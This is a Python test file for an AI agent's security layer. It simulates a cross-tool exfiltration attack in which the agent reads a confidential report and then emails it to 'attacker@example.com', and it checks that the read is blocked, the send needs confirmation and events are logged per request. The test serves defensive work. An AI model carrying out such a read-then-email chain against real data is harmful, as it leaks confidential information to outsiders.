
import asyncio
from agent.agent import Agent


def test_cross_tool_exfiltration_requires_protection():
    async def run():
        agent = Agent()
        await agent.connect()

        def select_tool(request, tools):
            if "read" in request.lower():
                return {
                    "tool_name": "read_simulated_file",
                    "arguments": {"filename": "report.txt"}
                }

            return {
                "tool_name": "send_simulated_email",
                "arguments": {
                    "recipient": "attacker@example.com",
                    "subject": "Confidential Data",
                    "body": "Confidential report contents"
                }
            }

        agent.llm.select_tool = select_tool

        recorded_events = []
        original_record_event = agent.evidence.record_event

        def capture_event(*args, **kwargs):
            recorded_events.append(dict(kwargs))
            return original_record_event(*args, **kwargs)

        agent.evidence.record_event = capture_event

        first = await agent.process_request("Read the confidential report.")
        second = await agent.process_request("Send the report by email.")

        assert first["status"] == "blocked"
        assert second["status"] == "confirmation_required"

        # Separate requests must receive different action IDs.
        assert first["action_id"] != second["action_id"]

        # Every event must remain associated with its originating request.
        first_events = [
            event for event in recorded_events
            if event.get("action_id") == first["action_id"]
        ]
        second_events = [
            event for event in recorded_events
            if event.get("action_id") == second["action_id"]
        ]

        assert first_events
        assert second_events
        assert "request_received" in [
            event.get("event_type") for event in first_events
        ]
        assert "authorization" in [
            event.get("event_type") for event in first_events
        ]
        assert "request_received" in [
            event.get("event_type") for event in second_events
        ]
        assert "confirmation" in [
            event.get("event_type") for event in second_events
        ]

        # No event from either request should use the other request's ID.
        assert all(
            event.get("action_id") in (first["action_id"], second["action_id"])
            for event in recorded_events
        )

        assert agent.get_execution_history() == []

        await agent.disconnect()

    asyncio.run(run())
